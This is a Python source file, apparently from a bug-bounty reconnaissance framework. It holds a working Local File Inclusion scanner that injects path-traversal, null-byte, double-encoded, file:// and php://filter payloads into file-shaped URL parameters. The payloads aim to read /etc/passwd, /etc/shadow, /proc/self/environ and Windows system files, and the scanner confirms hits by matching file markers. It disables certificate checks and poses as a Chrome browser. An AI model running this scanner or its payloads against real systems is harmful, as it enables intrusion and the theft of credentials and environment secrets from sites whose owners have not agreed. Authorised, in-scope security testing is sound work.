#!/usr/bin/env python3
"""LFI probe lane — Local File Inclusion via path-shaped params.

Detects LFI by injecting OS-file paths with unique, impossible-to-fake content
(the shebang in /etc/passwd, the [extensions] section header in Windows win.ini)
and matching those exact markers in the response.

Multiple traversal variants per target so one WAF-filter gotcha doesn't blind
us; a single matching marker in any variant's response confirms the bug.

Candidates: in-scope Urls whose params include path/file-shaped names
(file, path, filename, include, template, page, view, doc, …).
"""
import argparse
import json
import os
import sys
import time
from datetime import datetime, timedelta
from urllib.parse import urlencode, urlsplit, urlunsplit

sys.path.insert(0, "/opt/watch")

import requests  # noqa: E402
import urllib3  # noqa: E402

urllib3.disable_warnings()

from mongoengine import Document  # noqa: E402
from mongoengine.fields import DateTimeField, StringField  # noqa: E402

from database.db import Urls, upsert_finding  # noqa: E402
from utils.recon import (  # noqa: E402
    Deadline, alert, env_int, host_of, in_scope, log, meets_floor, scope_index,
)

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36")

# Param names whose VALUE is likely treated as a local filesystem path.
LFI_PARAM_NAMES = frozenset({
    "file", "filename", "path", "filepath", "include", "template", "page",
    "view", "doc", "docfile", "document", "img", "image", "load", "load_file",
    "require", "read", "download", "fetch", "render", "config", "conf",
    "layout", "module", "action", "lang", "locale", "theme", "resource",
    "static", "asset", "dir", "folder",
})

# (variant, payload_template, marker, severity)
# Template receives {file} placeholder which is replaced per file.
LFI_PAYLOADS = [
    ("direct",          "{file}"),
    ("traverse-5",      "../../../../../{file}"),
    ("traverse-10",     "../../../../../../../../../../{file}"),
    ("null-byte",       "{file}%00.jpg"),
    ("url-encoded",     "..%2f..%2f..%2f..%2f..%2f{file}"),
    ("double-encoded",  "..%252f..%252f..%252f..%252f..%252f{file}"),
    ("prefix-slash",    "/{file}"),
    ("file-proto",      "file:///{file}"),
    ("php-filter",      "php://filter/convert.base64-encode/resource={file}"),
]

# (os, abspath, markers) — markers are substrings that only appear in the real
# file content, never in a generic error page. Each file has 2+ markers required
# so a 404 that happens to mention "bin" can't match.
LFI_FILES = [
    ("linux", "etc/passwd",
     ("root:x:0:0:", "/bin/bash", "daemon:x:1:1:")),
    ("linux", "etc/shadow",
     ("root:$", "root:*", "daemon:*")),   # best-case; usually unreadable
    ("linux", "proc/self/environ",
     ("PATH=", "SHELL=", "HOME=")),
    ("linux", "etc/hosts",
     ("localhost", "127.0.0.1", "::1")),
    ("windows", "windows/win.ini",
     ("[extensions]", "[fonts]", "[mci extensions]")),
    ("windows", "windows/system32/drivers/etc/hosts",
     ("127.0.0.1", "localhost")),
    ("windows", "boot.ini",
     ("[boot loader]", "timeout=")),
]


class LfiProbe(Document):
    program_name = StringField(required=True)
    target = StringField(required=True)
    host = StringField()
    where = StringField()            # "query:file"
    variant = StringField()
    probe_file = StringField()
    status_code = StringField(default="")
    hit = StringField(default="")    # non-empty = Finding emitted
    planted_at = DateTimeField(default=datetime.now)

    meta = {
        "collection": "lfi_probes",
        "indexes": [
            {"fields": ["program_name", "target", "variant", "probe_file"],
             "unique": True},
            {"fields": ["program_name", "-planted_at"]},
        ],
    }


def _candidates(index, limit, replant_cutoff, deadline):
    recently = {p.target for p in LfiProbe.objects(planted_at__gte=replant_cutoff).only("target")}
    seen, out = set(), []
    q = {"params__in": list(LFI_PARAM_NAMES)}
    rows = (Urls.objects(**q).only("program_name", "url", "path", "params", "subdomain")
            .no_cache().batch_size(128))
    try:
        for row in rows:
            if deadline.expired() or len(out) >= limit:
                break
            lfi_params = sorted({p for p in (row.params or []) if p.lower() in LFI_PARAM_NAMES})
            if not lfi_params:
                continue
            url = row.url or ""
            host = host_of(url) or (row.subdomain or "")
            if not host:
                continue
            scopes, oos = index.get(row.program_name, ([], []))
            if not in_scope(host, scopes, oos):
                continue
            sp = urlsplit(url if "://" in url else f"https://{host}{row.path or '/'}")
            base = urlunsplit((sp.scheme or "https", sp.netloc, sp.path or "/", "", ""))
            key = (row.program_name, (sp.netloc + sp.path).lower(), tuple(lfi_params))
            if key in seen or base in recently:
                continue
            seen.add(key)
            out.append((row.program_name, base, lfi_params, host))
    finally:
        if rows._cursor_obj is not None:
            rows._cursor_obj.close()
    return out


def _record(program, target, host, where, variant, probe_file, status, hit):
    try:
        LfiProbe(program_name=program, target=target, host=host, where=where,
                 variant=variant, probe_file=probe_file,
                 status_code=str(status) if status else "",
                 hit=hit or "").save()
    except Exception:
        pass


def _probe_param(sess, program, base, p, host, rate, timeout):
    """Try every (variant × file) combination on one param. Return count of
    requests sent (not findings — those are upserted on-the-fly)."""
    sent = 0
    for variant, tpl in LFI_PAYLOADS:
        for os_kind, filename, markers in LFI_FILES:
            # Windows files only make sense in Windows-style variants + no
            # traversal for Windows (abspath works via drive letter or UNC;
            # keep this simple — only traverse Linux files, drop-root Windows).
            if os_kind == "windows" and ".." in tpl:
                continue
            payload = tpl.format(file=filename)
            qs = urlencode({p: payload})
            url = f"{base}?{qs}"
            try:
                r = sess.get(url, timeout=timeout, allow_redirects=False,
                             verify=False)
                body = (r.text or "")[:8192]
                status = r.status_code
            except Exception:
                body, status = "", None
            sent += 1
            time.sleep(rate)
            if not body:
                _record(program, url, host, f"query:{p}", variant, filename,
                        status, "")
                continue
            hits = [m for m in markers if m in body]
            if len(hits) < 2:
                _record(program, url, host, f"query:{p}", variant, filename,
                        status, "")
                continue
            # Real LFI: 2+ unique markers from the real file in the response.
            _record(program, url, host, f"query:{p}", variant, filename,
                    status, ",".join(hits))
            is_new = upsert_finding({
                "program_name": program,
                "target": url,
                "source": "lfi",
                "name": f"lfi:{os_kind}:{filename.split('/')[-1]}",
                "severity": "critical" if "passwd" in filename or "shadow" in filename
                            or "environ" in filename else "high",
                "matched": f"{host}|query:{p}|{variant}",
                "extra": {"where": f"query:{p}", "variant": variant,
                          "os": os_kind, "file": filename, "markers_hit": hits,
                          "excerpt": body[:600],
                          "note": f"LFI confirmed: {variant} variant pulled "
                                  f"{filename} ({len(hits)} unique markers)"},
            })
            sev = "critical" if ("passwd" in filename or "shadow" in filename
                                 or "environ" in filename) else "high"
            if is_new and meets_floor(sev):
                alert(f"[lfi] {sev.upper()} LFI · {variant}/{filename} · query:{p} · {base}")
    return sent


def run(max_minutes, max_urls, rate, timeout, replant_days):
    deadline = Deadline(max_minutes)
    index = scope_index()
    cutoff = datetime.now() - timedelta(days=replant_days)
    cands = _candidates(index, max_urls, cutoff, deadline)
    log(f"--- LFI probe: {len(cands)} candidate(s)")
    totals = {"candidates": len(cands), "probes": 0}
    sess = requests.Session()
    sess.headers.update({"User-Agent": UA, "Accept": "*/*"})
    for program, base, params, host in cands:
        if deadline.expired():
            break
        for p in params[:3]:        # cap params per candidate
            if deadline.expired():
                break
            try:
                totals["probes"] += _probe_param(sess, program, base, p, host,
                                                 rate, timeout)
            except Exception:
                pass
    log(f"=== LFI probe: {totals['probes']} requests across {totals['candidates']} "
        f"candidates ===")
    return totals


def main():
    ap = argparse.ArgumentParser(description="LFI probe lane")
    ap.add_argument("--max-minutes", type=float, default=None)
    ap.add_argument("--max-urls", type=int, default=env_int("LFI_MAX_URLS", 30))
    ap.add_argument("--rate", type=float, default=float(os.getenv("LFI_RATE", "0.3")))
    ap.add_argument("--timeout", type=int, default=env_int("LFI_TIMEOUT", 10))
    ap.add_argument("--replant-days", type=int, default=env_int("LFI_REPLANT_D", 14))
    args = ap.parse_args()
    out = run(args.max_minutes, args.max_urls, args.rate, args.timeout, args.replant_days)
    print(json.dumps(out or {}))


if __name__ == "__main__":
    main()
